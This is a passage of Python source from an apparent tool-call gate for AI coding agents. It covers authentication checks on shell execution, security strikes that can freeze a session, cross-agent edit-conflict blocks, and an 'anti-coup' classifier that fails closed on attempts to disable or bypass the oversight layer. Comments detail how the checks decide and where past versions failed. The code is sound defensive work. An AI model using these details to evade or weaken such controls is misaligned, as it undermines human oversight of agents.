        # user_id, and the old message could not tell those apart. The operator
        # was left inferring a ContextVar's state from a sentence that
        # mentioned neither.
        #
        # ai_gate_explain IS NOT THE ANSWER HERE: it is surface=local_only, so
        # the one instrument that explains a gate refusal is unavailable ON the
        # gate — the instrument behind the block it explains (law 311bf3e6).
        # Its own allowlist entry already names the right end state: "retire
        # when the ladder and strike tables are SELF-DESCRIBING ON THE REFUSAL
        # ENVELOPE". This is that, for this rung.
        #
        # THE OLD REMEDY WAS ITSELF UNREACHABLE FOR THE CALLER IT REFUSED:
        # "Sign in through the Dashboard/Codenexus flow or run `aidocs
        # operator-login`" is a LOCAL act a remote WebMCP principal cannot
        # perform, so the refusal named a door absent from its surface.
        # THE VERDICT STAYS ON THE FAÇADE; ONLY THE MESSAGE READS THE DIAG.
        # Corrected after Gate 2b: routing the VERDICT through
        # `_authenticated_uid_diag` looked like a pure refactor (the façade is a
        # one-line delegation to it) and was NOT. Two suites stub the FAÇADE —
        # test_defect_F_bash_refusal_ignores_a_fully_authenticated_gate_principal
        # and test_delegated_shell_does_not_bypass_login — so calling past it
        # ran the REAL ladder and let a caller through that both suites require
        # refused. A message change had silently become an authority change,
        # which is exactly what this commit claimed it was not.
        #
        # It also surfaced something worth keeping: with the façade stubbed to
        # "" the real ladder's rung 0 answers `ok`, so the rendered ladder can
        # now read `gate_principal=ok` on a REFUSAL. That is #614/F itself made
        # legible — the shell door and the gate disagreeing about the same
        # caller — and it is a diagnosis, not a grant. Which rung actually
        # decides is the operator's call and the phase-4 AgentExecutionIdentity
        # contract's job, not something to slip in behind a message fix.
        del is_privileged_caller
        diag: list[dict[str, Any]] = []
        try:
            from .mcp_server_runtime_helpers import current_calling_host_session_id
            from .project_authority import _authenticated_uid

            host_session_id = str(current_calling_host_session_id() or "").strip()
            user_id = _authenticated_uid(project_root, host_session_id)
        except Exception:
            user_id = ""
            host_session_id = ""
        if user_id:
            return None
        try:
            from .project_authority import _authenticated_uid_diag

            _, diag = _authenticated_uid_diag(project_root, host_session_id)
        except Exception:
            diag = []
        try:
            self._record_event(
                project_root,
                "bash_policy_block",
                tool_name,
                "blocked",
                session_id=session_id,
                reason=(
                    "Unauthenticated caller — shell execution requires an "
                    "authenticated operator."
                ),
                matched_rule="policy.unauthenticated_host_session",
            )
        except Exception:
            pass
        return ToolDecision(
            allowed=False,
            reason=(
                "Refused: shell execution requires an authenticated operator. "
                # KEPT: this is the RIGHT remedy for a local caller, and the
                # three local rungs are the only ones a local caller has. It was
                # briefly deleted as "unreachable advice" — true for a remote
                # principal, wrong for everyone else. The ladder appended below
                # is what tells the two apart, so the advice is qualified rather
                # than removed.
                "Sign in through the Dashboard/Codenexus flow or run "
                "`aidocs operator-login`, then retry. "
                + _summarise_auth_ladder(diag)
            ),
            blocked_by="bash_policy",
        )

    @staticmethod
    def _normalized_tool(tool_name: str) -> str:
        """Bare lowercase tool name with mcp__aidocs__/mcp__ prefix stripped."""
        n = (tool_name or "").strip().lower()
        for prefix in ("mcp__aidocs__", "mcp__"):
            if n.startswith(prefix):
                return n[len(prefix) :]
        return n

    def _host_session_ids(self, project_root: Path, session_id: str) -> list[str]:
        """Current session ids for session-bound task-artifact recognition:
        the managed session_id PLUS the host (CC) session UUID stamped by the
        hook as last_host_session_id. The harness writes task/deploy output to
        ``<TEMP>/claude/<slug>/<host-uuid>/tasks/``, so the host UUID is the
        binding that lets THIS session read its own output (and refuses other
        sessions'). #464: ALSO includes the owned host-id chain — every host
        uuid the authenticated hooks stamped for this managed session
        (host ids rotate on CLI resume) plus the harness transcript-dir
        uuid (the axis the task-artifact home is actually keyed by).
        De-duplicated, empties dropped."""
        out: list[str] = []
        seen: set[str] = set()

        def _add(value: str) -> None:
            v = str(value or "").strip()
            if v and v.lower() not in seen:
                seen.add(v.lower())
                out.append(v)

        sid = str(session_id or "").strip()
        _add(sid)
        try:
            _add(self.hub.query_gate.get_last_host_session_id(project_root, sid) or "")
        except Exception:
            pass
        try:
            for cid in self.hub.query_gate.get_host_session_id_chain(project_root, sid) or []:
                _add(cid)
        except Exception:
            pass
        return out

    def _resolve_actor(self, project_root: Path, session_id: str) -> tuple[str, str]:
        """Resolve (actor, lane_id) for a tool-call security strike.

        actor ∈ {agent, subagent, lane_worker} (operator is the prompt
        path). #360: delegates to the ONE identity seam
        (``gate_tool._strike_actor_and_lane`` →
        ``task_actor_identity.resolve_task_actor``). The old read of the
        session's shared ``query_gate.current_lane_id`` is gone — that is
        the TASK's file-lane scope, session-shared state, so a CONDUCTOR
        strike thrown while any lane was bound got attributed to a
        lane_worker. The seam keys on the CALLER's authenticated identity
        (env stamp / principal / #217 registry), so attribution follows
        the actor, not whatever the session was doing.
        """
        del session_id  # scope axis is handled downstream; actor is per-caller
        from .gate_tool import _strike_actor_and_lane

        return _strike_actor_and_lane(project_root)

    def _security_strike(
        self,
        project_root: Path,
        session_id: str,
        family: str,
        tool_name: str,
        target: str,
    ):
        """Record a repeated-security-violation strike; may create a freeze
        on the threshold-th strike. Returns a ViolationOutcome or None.
        Best-effort: never raises into the gate path.
        """
        try:
            from .security_violation_service import SecurityViolationService

            actor, lane_id = self._resolve_actor(project_root, session_id)
            # Per-agent strike/freeze scope: the CALLING agent's host_session_id
            # so one agent's strikes never freeze co-session siblings. user_id
            # is attribution only.
            try:
                from .mcp_server_runtime_helpers import current_calling_host_session_id

                _host = (current_calling_host_session_id() or "").strip()
            except Exception:
                _host = ""
            try:
                from .identity_resolver import current_user

                _uid = str(current_user(project_root)[0] or "")
            except Exception:
                _uid = ""
            return SecurityViolationService(self.hub).record_and_escalate(
                project_root,
                session_id=session_id,
                family=family,
                actor=actor,
                lane_id=lane_id,
                target=str(target or ""),
                tool_name=tool_name,
                host_session_id=_host,
                user_id=_uid,
            )
        except Exception:
            return None

    @staticmethod
    def _augment_reason(reason: str, outcome) -> str:
        msg = getattr(outcome, "message", "") if outcome else ""
        return f"{reason}\n\n{msg}" if msg else reason

    def check_tool(
        self,
        project_root: Path,
        tool_name: str,
        tool_input: dict[str, object] | None = None,
    ) -> ToolDecision:
        """Check if a tool call should be allowed. Agent-agnostic.

        Returns ToolDecision with allowed=True/False and reason/advisory text.
        Adapters translate this into host-specific responses.

        #1223 / r0b2: for a shell tool (Bash / ai_run) EVERY verdict -- every
        return of the cascade, the early tiers before the session is even
        resolved included -- yields exactly ONE durable ``bash_gate_decision``
        row, written here and nowhere else. The cascade only notes a detailed
        reason (``_note_bash_decision``); the verdict itself is always read
        from the returned ToolDecision. If the cascade raises, an ``other``
        row naming the exception class is written and the error propagates.
        """
        # DO NOT TOUCH sentinel (see dnt_edit_gate):
        # an ATTENTION header + a SUBAGENT ban. Checked BEFORE every other
        # tier for native AND MCP edit tools (PreToolUse fires for both, and
        # only the hook holds the subagent's agent_id): a Claude Code subagent
        # is refused -- in the main tree and in a registered worktree, grants
        # or not -- and the main agent proceeds through the normal cascade
        # with the attention banner added to an allowed decision.
        from .dnt_edit_gate import hook_edit_verdict

        dnt_reason, dnt_attention = hook_edit_verdict(project_root, tool_name, tool_input)
        if dnt_reason:
            return ToolDecision(
                allowed=False,
                reason=dnt_reason,
                blocked_by="tier0_edit_redirect",
                matched_rule="dnt_protected",
            )
        if not _shell_gate_tool(tool_name):
            decision = self._check_tool_cascade(project_root, tool_name, tool_input)
            if dnt_attention and decision.allowed:
                decision.advisory = "\n".join(x for x in (decision.advisory, dnt_attention) if x)
            return decision
        ctx: dict[str, Any] = {"session_id": "", "note": None}
        token = _BASH_DECISION_CTX.set(ctx)
        command = str((tool_input or {}).get("command", ""))
        try:
            try:
                decision = self._check_tool_cascade(project_root, tool_name, tool_input)
            except Exception as exc:
                self._record_bash_decision(
                    project_root,
                    ctx["session_id"],
                    command,
                    "other",
                    f"gate raised {type(exc).__name__}",
                )
                raise
            verdict, reason = self._final_bash_verdict(decision, ctx["note"])
            self._record_bash_decision(project_root, ctx["session_id"], command, verdict, reason)
            return decision
        finally:
            _BASH_DECISION_CTX.reset(token)

    @staticmethod
    def _final_bash_verdict(
        decision: ToolDecision,
        note: tuple[str, str] | None,
    ) -> tuple[str, str]:
        """(closed-vocabulary verdict, reason) for the one bash row.

        The verdict is the RETURNED decision's, never the note's: a site that
        noted 'ask_confirmed' can still be refused further down the cascade.
        A noted reason is used only when it describes the same outcome class
        (allowed vs refused) as the returned decision.
        """
        noted_verdict, noted_reason = note if note else ("", "")
        if decision.allowed:
            verdict = "ask_confirmed" if noted_verdict == "ask_confirmed" else "allow"
            fallback = decision.advisory and "allowed with advisory" or "allowed"
            same_class = noted_verdict in ("allow", "ask_confirmed")
        else:
            verdict = "ask" if getattr(decision, "needs_confirmation", False) else "block"
            blocked_by = str(getattr(decision, "blocked_by", "") or "")
            fallback = (
                f"{blocked_by}: {decision.reason}" if blocked_by else str(decision.reason or "")
            ) or "refused"
            same_class = noted_verdict in ("block", "ask")
        reason = noted_reason if (same_class and noted_reason) else fallback
        return verdict, reason

    def _check_tool_cascade(
        self,
        project_root: Path,
        tool_name: str,
        tool_input: dict[str, object] | None = None,
    ) -> ToolDecision:
        """The gate cascade behind ``check_tool`` (see its docstring)."""
        from .access_gate import (
            AccessGate,
            GateContext,
            PathInputConflict,
            _extract_path,
        )

        tool_input = tool_input or {}

        # Per-call effective_config snapshot. The cascade below reads
        # effective_config from up to several branches (security / dev); each
        # call is ~9 ms (MEASURED) and resolves the whole catalog. Within ONE
        # check_tool the config is a fixed snapshot, so resolve it AT MOST ONCE
        # and reuse — verdict-identical (same dict, every downstream .get incl.
        # the legacy gate/security fallback unchanged) and freshness-preserving
        # (the NEXT check_tool call re-reads). Lazy: branches that never read
        # config pay nothing.
        _eff_memo: dict = {}

        def _effective():
            if "v" not in _eff_memo:
                _eff_memo["v"] = self.runtime.effective_config(project_root)
            return _eff_memo["v"]

        # Path-input conflict refusal (co-conductor 2026-04-30).
        # Multiple path-shaped keys (file_path / filePath / path /
        # notebook_path / notebookPath) resolving to distinct values
        # is ambiguous input — refused at the trust boundary before
        # any gate runs, so different gates cannot decide on different
        # paths within the same call. Single source of truth for
        # downstream extractors.
        try:
            _extract_path(tool_input)
        except PathInputConflict as _path_conflict:
            return ToolDecision(
                allowed=False,
                reason=(f"Tool `{tool_name}` blocked: {_path_conflict}"),
                blocked_by="path_input_conflict",
            )

        # ─── Cross-agent conflict gate (Outer Gate App Metadata clause 3) ──
        # Refuse a single-path file edit that would race a DIFFERENT live
        # agent (any chat) already owning the target file. Sourced from the
        # existing session_lane_agents lane scope — inert when no lanes are
        # live (connected_agents == []), so ordinary solo edits are
        # unaffected. Fail-open on any internal error: a bug here must never
        # wrongly block; the normal cascade below still runs. Placed right
        # after the path-conflict guard so _extract_path is already validated.
        try:
            import os as _os

            from . import cross_agent_coordination as _coord

            _edit_path = _extract_path(tool_input)
            if _edit_path:
                try:
                    from .mcp_server_runtime_helpers import (
                        current_calling_host_session_id as _cchsi,
                    )

                    _caller_host = (_cchsi() or "").strip()
                except Exception:
                    _caller_host = ""
                _xconf = _coord.edit_conflict_for_tool(
                    project_root,
                    tool_name,
                    _edit_path,
                    caller_worker_id=_os.environ.get("AIDOCS_EXPERT_ID", "").strip(),
                    caller_host_session_id=_caller_host,
                )
                if _xconf:
                    # #107 pause/resume protocol: the refusal is not a dead
                    # end — stamp the caller lane blocked_on_conflict (peer
                    # identity attached) and emit the lane_file_conflict
                    # signal so the conductor sees the blocked set in
                    # plan_conductor_status and arbitrates; the worker WAITS
                    # for plan_conductor_resume_lane instead of retry-spinning.
                    _stamped = None
                    try:
                        _stamped = _coord.stamp_conflict_block(
                            project_root,
                            _os.environ.get("AIDOCS_EXPERT_ID", "").strip(),
                            _xconf,
                        )
                        self.hub.execution.record_event(
                            project_root,
                            event_kind="lane_file_conflict",
                            source_kind="cross_agent_gate",
                            session_id=(_stamped or {}).get("session_id") or None,
                            capability_name=tool_name,
                            action_kind="conflict",
                            target_entity=str(_xconf.get("file_path") or "")[:300],
                            status="blocked",
                            payload={
                                "blocked_lane_id": (_stamped or {}).get("lane_id", ""),
                                "blocked_worker_id": (_stamped or {}).get("worker_id", ""),
                                "peer_lane_id": _xconf.get("owner_lane_id", ""),
                                "peer_session_id": _xconf.get("owner_session_id", ""),
                                "file_path": _xconf.get("file_path", ""),
                            },
                        )
                    except Exception:
                        pass  # stamp/signal is best-effort; the refusal stands
                    return ToolDecision(
                        allowed=False,
                        reason=(
                            _xconf["doctrine"]
                            + " The conductor has been signaled (lane_file_conflict"
                            + (
                                f"; your lane {_stamped['lane_id']} is marked blocked_on_conflict"
                                if _stamped
                                else ""
                            )
                            + "). WAIT for plan_conductor_resume_lane — do not retry "
                            "until the conductor resumes your lane."
                        ),
                        blocked_by="cross_agent_scope_conflict",
                    )
        except Exception:
            # Conflict probe must never break the gate — fall through.
            pass

        # ─── SEC-012 (2026-04-22) decision-trace accumulator ──────────
        # Built at entry, each layer appends a {layer, result, notes}
        # entry via _sec012_trace.add(...), emission at every return
        # path via _sec012_finalize(). Opt-in via config
        # security.emit_decision_trace. Accumulation is free (list
        # append); emission is the expensive part and is gated.
        from .decision_trace import DecisionTrace, is_trace_enabled

        _sec012_trace = DecisionTrace(
            tool_name=tool_name,
            tool_input=dict(tool_input) if isinstance(tool_input, dict) else {},
        )

        # Advise-and-continue accumulator. A gate that wants to NUDGE without
        # short-circuiting the law cascade (e.g. the test-retry gate's 1st/2nd
        # run) appends here and falls through; the text rides on whichever
        # ALLOW decision the cascade ultimately exits through. Block/confirm
        # decisions ignore it — their own reason dominates. This is what makes
        # "advise on retry, but still run the full bash-policy/dangerous-chain/
        # judge cascade" possible without an early-return allow that would skip
        # downstream law.
        _pending_advisories: list[str] = []

        # Deferred test-retry bookkeeping (#582). `test_retry` is a
        # BEHAVIOURAL counter — "you already ran this verification and it told
        # you what it had to tell you". Recording the invocation at the gate,
        # before the law cascade had decided anything, made it count ATTEMPTS
        # instead: a command refused downstream for the SHAPE of an argument
        # never ran, produced no signal, taught the agent nothing — and still
        # spent a unit of retry budget. Three of those and the gate announced
        # "this verification has already run multiple times", which is false
        # and sends the agent to the wrong repair, since only an EDIT clears
        # the counter. Input-shape rejection and behavioural repetition are
        # different categories and no longer share a counter. Every ALLOW path
        # downstream of the retry gate exits through _sec012_finalize, so the
        # count still rises on exactly the invocations that reach execution.
        _pending_test_invocation: list[tuple[str, str]] = []

        def _sec012_finalize(decision: ToolDecision) -> ToolDecision:
            if decision.allowed and _pending_test_invocation:
                _key, _lane = _pending_test_invocation[0]
                self._record_test_invocation(project_root, session_id, _key, lane_id=_lane)
            if decision.allowed and _pending_advisories:
                _parts = [*_pending_advisories]
                if decision.advisory:
                    _parts.append(decision.advisory)
                decision.advisory = " ".join(p for p in _parts if p)
            _sec012_trace.set_final(
                allowed=bool(decision.allowed),
                reason=str(decision.reason or ""),
                blocked_by=str(decision.blocked_by or ""),
            )
            if is_trace_enabled(project_root):
                try:
                    self.hub.execution.record_event(
                        project_root,
                        event_kind="tool_decision_trace",
                        source_kind="sec012_trace",
                        session_id=_sec012_trace.session_id or None,
                        capability_name="check_tool",
                        action_kind="trace",
                        target_entity=tool_name,
                        status="allowed" if decision.allowed else "blocked",
                        payload=_sec012_trace.to_payload(),
                    )
                except Exception:
                    pass
            return decision

        # ─── Anti-coup canonical authority (2026-05) ──────────────────
        # Every agent-invoked mutation that can install/remove/disable/
        # bypass/shadow/weaken AIDOCS routes through ONE verdict here —
        # shell commands AND file/config tool surfaces alike. Placed after
        # the break-glass kill switch (the emergency key wins) and the
        # path-input-conflict check (single source of truth for the path),
        # before any other gate. Fails CLOSED on uncertainty.
        try:
            from .anticoup import classify_tool as _anticoup_classify

            _coup = _anticoup_classify(tool_name, dict(tool_input))
        except Exception:
            # T0 invariant: import/availability failure at the chokepoint
            # must NOT silently skip the law. Fail CLOSED by DEFAULT for
            # anything power-changing, using NO mutation list (which could
            # drift / miss unknown ai_* writers): block when the call
            # carries a command, OR carries a path and is not one of a
            # tiny, stable set of universally-safe READ tools. Reads /
            # tools with neither a command nor a path fall through so a
            # broken module cannot brick the whole transport.
            _ti_fc = dict(tool_input)
            _cmd_fc = _ti_fc.get("command")
            _mut_bearing = isinstance(_cmd_fc, str) and bool(_cmd_fc.strip())
            if not _mut_bearing:
                _nt_fc = tool_name.strip().lower()
                for _p_fc in ("mcp__aidocs__", "mcp__"):
                    if _nt_fc.startswith(_p_fc):
                        _nt_fc = _nt_fc[len(_p_fc) :]
                        break
                # Tiny stable safe-read allowlist (no mutation list → no
                # drift; unknown ai_* writers fail closed here).
                _safe_reads_fc = (
                    "read",
                    "grep",
                    "glob",
                    "ls",
                    "notebookread",
                )
                _has_path_fc = any(
                    isinstance(_ti_fc.get(k), str) and _ti_fc.get(k).strip()
                    for k in (
                        "file_path",
                        "filePath",
                        "path",
                        "notebook_path",
                        "notebookPath",
                        "target",
                        "dest",
                        "destination",
                    )
                )
                _mut_bearing = _has_path_fc and _nt_fc not in _safe_reads_fc
            if _mut_bearing:
                _sec012_trace.add("anticoup", "unavailable_fail_closed")
                try:
                    self.hub.execution.record_event(
                        project_root,
                        event_kind="anticoup_verdict",
                        source_kind="agent_orchestrator.check_tool",
                        capability_name=tool_name,
                        action_kind="evaluate",
                        target_entity=str(tool_name)[:200],
                        status="deny",
                        payload={
                            "tool_name": tool_name,
                            "kind": "unavailable",
                            "decision": "deny",
                            "reason": "anti-coup authority unavailable",
                        },
                    )
                except Exception:
                    pass
                return _sec012_finalize(
                    ToolDecision(
                        allowed=False,
                        reason=(
                            "anti-coup authority unavailable; refusing a "
                            "power-changing call (fail closed)"
                        ),
                        blocked_by="anticoup_unavailable",
                    ),
                )
            _coup = None  # non-mutation call → other gates still run.
        if _coup is not None and _coup.decision in ("deny", "confirm"):
            _sec012_trace.add(
                "anticoup",
                "block" if _coup.decision == "deny" else "confirm",
                kind=_coup.kind,
                jurisdiction=_coup.jurisdiction,
            )
            try:
                self.hub.execution.record_event(
                    project_root,
                    event_kind="anticoup_verdict",
                    source_kind="agent_orchestrator.check_tool",
                    capability_name=tool_name,
                    action_kind="evaluate",
                    target_entity=str(tool_name)[:200],
                    status=_coup.decision,
                    payload={
                        "tool_name": tool_name,
                        "kind": _coup.kind,
                        "decision": _coup.decision,
                        "jurisdiction": _coup.jurisdiction,
                        "label": _coup.label,
                        "reason": _coup.reason,
                    },
                )
            except Exception:
                pass
            _jx = (
                "; the registered tool would run OUTSIDE AIDOCS jurisdiction"
                if _coup.jurisdiction == "out"
                else ""
            )
            if _coup.decision == "deny":
                return _sec012_finalize(
                    ToolDecision(
                        allowed=False,
                        reason=(
                            f"anti-coup: {_coup.kind} blocked ({_coup.reason or _coup.label}){_jx}"
                        ),
                        blocked_by=f"anticoup_{_coup.kind}",
                    ),
                )
            return _sec012_finalize(
                ToolDecision(
                    allowed=False,
                    needs_confirmation=True,
                    reason=(
                        f"anti-coup: {_coup.kind} requires operator "
                        f"approval ({_coup.reason or _coup.label}){_jx}"
                    ),
                    blocked_by=f"anticoup_{_coup.kind}",
                    risk_class=f"control_plane:{_coup.kind}",
                    jurisdiction=_coup.jurisdiction,
                ),
            )
        _sec012_trace.add("anticoup", "pass")

        # Explicitly disabled tools (TodoWrite / TodoRead): refuse with
        # a short advisory pointing to the AIDOCS replacement. Fires
        # BEFORE managed-mode check so the block is consistent whether
        # or not a session is bound. CC's periodic "TodoWrite hasn't
        # been used" reminder is host-native and can't be suppressed
        # from here — agents should ignore the nag on this project.
        _norm_disabled = tool_name.strip().lower()
        for _prefix in ("mcp__aidocs__", "mcp__"):
            if _norm_disabled.startswith(_prefix):
                _norm_disabled = _norm_disabled[len(_prefix) :]
                break
        if _norm_disabled in DISABLED_TOOLS:
            _sec012_trace.add(
                "disabled_tools",
                "block",
                matched=_norm_disabled,
            )
            return _sec012_finalize(
                ToolDecision(
                    allowed=False,
                    reason=DISABLED_TOOLS[_norm_disabled],
                    blocked_by="todowrite_disabled"
                    if _norm_disabled == "todowrite"
                    else f"{_norm_disabled}_disabled",
                ),
            )
        _sec012_trace.add("disabled_tools", "pass")

        # #253 empire §XIV: over the WebMCP gate, resolve managed mode STRICTLY per the
        # authenticated gate identity (per-conductor, never the global singleton),
        # so one tenant's activation cannot authorize another tenant's tools.
        # Local dispatch has no gate principal -> singleton path unchanged.
        from .mcp_server_runtime_helpers import current_gate_principal as _cgp
        from .mcp_server_runtime_helpers import resolve_conductor_key as _rck

        _gp = _cgp()
        _gate_uid = str(_gp.get("user_id") or "").strip() if isinstance(_gp, dict) else ""
        # #906 -- THIS READER IS NOT ALLOWED TO SPELL THE KEY ITSELF.
        #
        # It used to, and so did both writers, three different ways: the gate's
        # session_select wrote under the bare OAuth user_id, ai_session(connect)
        # wrote under the composed web-<sha256(user_id + conversation)>, and this
        # line picked one of them. A single reader can only match a single
        # writer, so choosing either side fixed one caller and broke the other --
        # measured both ways on 2026-08-25, the second time as 15 red checks on
        # the VPS smoke. The key now comes from resolve_conductor_key(), which
        # every writer calls too; see its docstring for the rungs and why the
        # principal rung is a granularity fallback and NOT an identity one.
        #
        # #855 hoisted this call OUT of the `if _gate_uid:` below, because the
        # LOCAL branch needs the caller's key too (see there for why). The
        # resolver is a ContextVar read plus, at most, a principal read: no I/O,
        # no side effects, safe to ask on every dispatch. On the local surface it
        # returns rung 'host_session' -- the shim's window id -- or ("", "none"),
        # which is the honest "this caller is nobody" the branch below relies on.
        # The name still says `gate` because #906's parity tests pin THIS
        # IDENTIFIER as the only permitted source for a host_session_id kwarg
        # anywhere in check_tool; it is the resolver's output on both surfaces.
        _gate_hsid = ""
        _key_rung = "none"
        try:
            _gate_hsid, _key_rung = _rck()
        except Exception:  # noqa: BLE001 -- a resolver fault never authorizes
            _gate_hsid, _key_rung = "", "none"
        from .managed_mode_service import explain_managed_session, identity_failure_refuses

        # The reason behind the LAST door verdict, kept so the unmanaged branch
        # below can tell an unidentified caller from a genuinely unmanaged one
        # (fail-open audit #5, identity recut 2026-09-29).
        _door_reason: list[str] = [""]

        def _door(**kw) -> tuple[str, bool]:
            """(session id, still-managed) from the #1027 authority door.

            THE SECOND VALUE IS NOT REDUNDANT. `stale_bind` /
            `managed_binding_names_no_session` mean "the binding names no
            usable session" -- they are the DENY-ish side of the door, and
            this gate must keep enforcing on them. Collapsing them into
            "unmanaged" makes check_tool return allowed=True for a
            destructive command: measured, not theorised (the pathb and
            bash-policy suites went green-to-allow on exactly that).
            """
            sid, reason = explain_managed_session(self.hub.managed_mode, project_root, **kw)
            _door_reason[0] = "" if sid else str(reason or "")
            if sid:
                return sid, True
            return "", reason.startswith("stale_bind:") or (
                reason == "managed_binding_names_no_session"
            )

        if _gate_uid:
            managed = self.hub.managed_mode.get_mode(
                project_root, host_session_id=_gate_hsid, strict=True
            )
            # #1027 THE AUTHORITY DOOR. `active` is DIAGNOSTIC and can report
            # True for a session that does not exist; this function DECIDES,
            # so it decides on the session that may actually act. `managed`
            # is kept for the trace and the session-id reads further down.
            _managed_sid, _managed_gate = _door(
                host_session_id=_gate_hsid,
                strict=True,
            )
        else:
            # #855 -- ASK WHO IS CALLING ON THE LOCAL PATH TOO.
            #
            # MEASURED 2026-08-20: a live session was refused a Write to its OWN
            # scratchpad as "ANOTHER session's", and the refusal MINTED A
            # SECURITY STRIKE (2/3 -- three freeze the session and need the very
            # operator whose absence the agent was working through).
            #
            # This branch was the cause. Local dispatch -- every Write/Edit from
            # a CLI conductor, i.e. the case that refused it -- carries no gate
            # principal, so get_mode was called with NO caller identity and fell
            # through to the DEPRECATED project singleton. `managed["session_id"]`
            # was then WHICHEVER SESSION BOUND THE PROJECT LAST, and everything
            # keyed off it downstream -- the `_host_session_ids` ownership bag,
            # the workspace-isolation verdict, the strike ledger -- answered a
            # question about the PROJECT when the caller had asked one about
            # ITSELF. With several sessions on one project (this repo carries
            # several) the caller's own workspace uuid is simply absent from that
            # bag, so the verdict is PROVEN FOREIGN on the caller's own
            # directory. Id rotation is not needed to reproduce it: two
            # concurrent sessions on one project are enough.
            #
            # #58 settled that per-conductor is authoritative and the singleton
            # is back-compat only, and #786 spent an entire investigation on this
            # same confusion. The managed-mode path was fixed then; the ISOLATION
            # path still resolved identity the old way and inherited the failure.
            #
            # SO: ask who is calling -- via `_gate_hsid`, the SAME
            # resolve_conductor_key() output the WebMCP branch uses, hoisted
            # above -- and ADOPT that answer only when it names an ACTIVE
            # session. strict=True so this second lookup can never hand the
            # singleton back a second time.
            #
            # THE KEY IS NOT RE-SPELLED HERE, and that is not a style point.
            # The first draft of this fix read current_calling_host_session_id()
            # into a local of its own, which is the #906 defect exactly: the row
            # key derived in a fourth place. #906 was measured twice in one day
            # in OPPOSITE directions (a web agent locked out, then 15 red smoke
            # checks after "fixing" it by repointing the reader), and its parity
            # tests pin `_gate_hsid` as the ONLY permitted source for a
            # host_session_id kwarg anywhere in this function. They caught the
            # draft. On the local surface the resolver's first rung IS that
            # stamp, so routing through it costs nothing and keeps one home.
            #
            # DELIBERATELY NOT a bare `get_mode(root, host_session_id=...)` in
            # place of the singleton call: a caller that IS named but has no
            # per-conductor binding leaves that returning INACTIVE, which would
            # trade a false "another session's workspace" for a false "managed
            # mode is not active" -- the same availability harm, wider. A caller
            # that cannot be resolved therefore keeps precisely the singleton it
            # has today (#672's carve-out: an actor claiming to be no one has
            # nothing substituted FOR it). Nothing loosens on either branch --
            # the caller's own session is a NARROWER and better-proven ownership
            # bag than the project's, never a wider one.
            managed = self.hub.managed_mode.get_mode(project_root)
            _managed_sid, _managed_gate = _door()
            if _gate_hsid:
                try:
                    _per_caller = self.hub.managed_mode.get_mode(
                        project_root, host_session_id=_gate_hsid, strict=True
                    )
                except Exception:  # noqa: BLE001 -- a resolver fault never authorizes
                    _per_caller = {}
                try:
                    # #1027 authority door -- SAME key (_gate_hsid, the
                    # #906-pinned source) and same strictness as the lookup
                    # above. The duck-typed isinstance guard below is kept
                    # deliberately: it is what the adoption test did before,
                    # and tightening or loosening it moves the verdict.
                    _per_sid, _per_gate = _door(
                        host_session_id=_gate_hsid,
                        strict=True,
                    )
                except Exception:  # noqa: BLE001 -- a resolver fault never authorizes
                    _per_sid, _per_gate = "", False
                if _per_sid and isinstance(_per_caller, dict) and _per_caller.get("active"):
                    managed = _per_caller
                    _managed_sid = _per_sid
                    _managed_gate = _per_gate
        _sec012_trace.managed_mode_active = bool(managed.get("active"))
        _sec012_trace.session_id = str(managed.get("session_id") or "")
        _note_bash_session(_sec012_trace.session_id.strip())

        if not _managed_gate and identity_failure_refuses(_door_reason[0], project_root):
            # BOOTSTRAP-EXEMPT MEANS UNBOUND, NOT UNIDENTIFIED (r0b1 ruling
            # a6f0d142-ebe; fail-open audit #5). An unidentified caller on a
            # commissioned project used to fall into the branch below, where a
            # system or bootstrap tool was allowed and skipped the whole cascade.
            # ToolGate.managed_mode_required already denies missing identity
            # BEFORE its bootstrap exemption; this is the same order.
            _sec012_trace.add(
                "managed_mode_gate",
                "block",
                reason="no_caller_identity",
            )
            return _sec012_finalize(
                ToolDecision(
                    allowed=False,
                    reason=(
                        "AIDOCS gate: the caller's identity could not be established "
                        f"({_door_reason[0]}), so no tool may run on this AIDOCS "
                        "project. A window reaches AIDOCS through its own host, "
                        "which supplies its session id."
                    ),
                    blocked_by="no_caller_identity",
                ),
            )

        if not _managed_gate:
            # Authoritative AIDOCS-project detection: marker file
            # (.MEMORY/.aidocs/index.aidocs), not bare .MEMORY/ dir.
            # A plain .MEMORY/ can be created by stray mkdir side
            # effects (e.g. pytest fixtures run with a different cwd)
            # and incorrectly trigger the "AIDOCS project detected
            # but managed mode is not active" block on subdirs that
            # aren't actually AIDOCS-managed. Match find_aidocs_project_root's
            # contract so the gate and the resolver agree on what an
            # AIDOCS project IS. (2026-04-24 flap fix.)
            from .mcp_server_runtime_helpers import is_aidocs_managed

            if is_aidocs_managed(project_root):
                # Normalize tool name once. CC prefixes MCP tools with
                # mcp__aidocs__; both prefixed and bare should be
                # treated equally against the allowlists.
                normalized = tool_name.strip().lower()
                for prefix in ("mcp__aidocs__", "mcp__"):
                    if normalized.startswith(prefix):
                        normalized = normalized[len(prefix) :]
                        break
                if normalized not in SYSTEM_TOOLS and normalized not in BOOTSTRAP_TOOLS:
                    _sec012_trace.add(
                        "managed_mode_gate",
                        "block",
                        normalized=normalized,
                        reason="managed_mode_inactive",
                    )
                    # #906 -- NAME THE KEY. This refusal used to be one sentence
                    # with no identity in it, which made a key mismatch between
                    # the writer and this reader UNFALSIFIABLE: connect answered
                    # `connected: true`, this answered "managed mode is not
                    # active", and nothing on either side said WHICH binding
                    # each was talking about. Diagnosing it took a live session
                    # and a code read; it should have taken one refusal.
                    #
                    # Same medicine as #557 (auth), #910 (the palace axis) and
                    # #914 (the trust skip): a refusal that cannot explain itself
                    # turns a five-minute fix into an unfalsifiable loop.
                    _why = (
                        "AIDOCS project detected but managed mode is not active. "
                        "Run /aidocs first to bind a session."
                    )
                    if _gate_uid:
                        _looked = _gate_hsid or "<none>"
                        _why = (
                            "managed mode is not active FOR THIS CALLER. Looked up "
                            f"the per-conductor binding under host_session_id "
                            f"'{_looked}' (gate principal '{_gate_uid}', key rung "
                            f"'{_key_rung}') and found none. That key comes from "
                            "resolve_conductor_key(), which every WRITER calls "
                            "too, so a binding made by ai_session(connect) or by "
                            "session_select for this principal should be visible "
                            "here -- if either reported success and this still "
                            # One literal, deliberately: an assertion reads this
                            # SOURCE, and splitting the phrase across two adjacent
                            # string literals hides it from that reader (#840).
                            "refuses, the two sides are resolving different identities"
                            " and THAT is the bug, not a missing bind. REMEDY: "
                            "call ai_session(mode='connect', session_id=...) in "
                            "this same conversation."
                        )
                        if _key_rung == "no_conversation_claim":
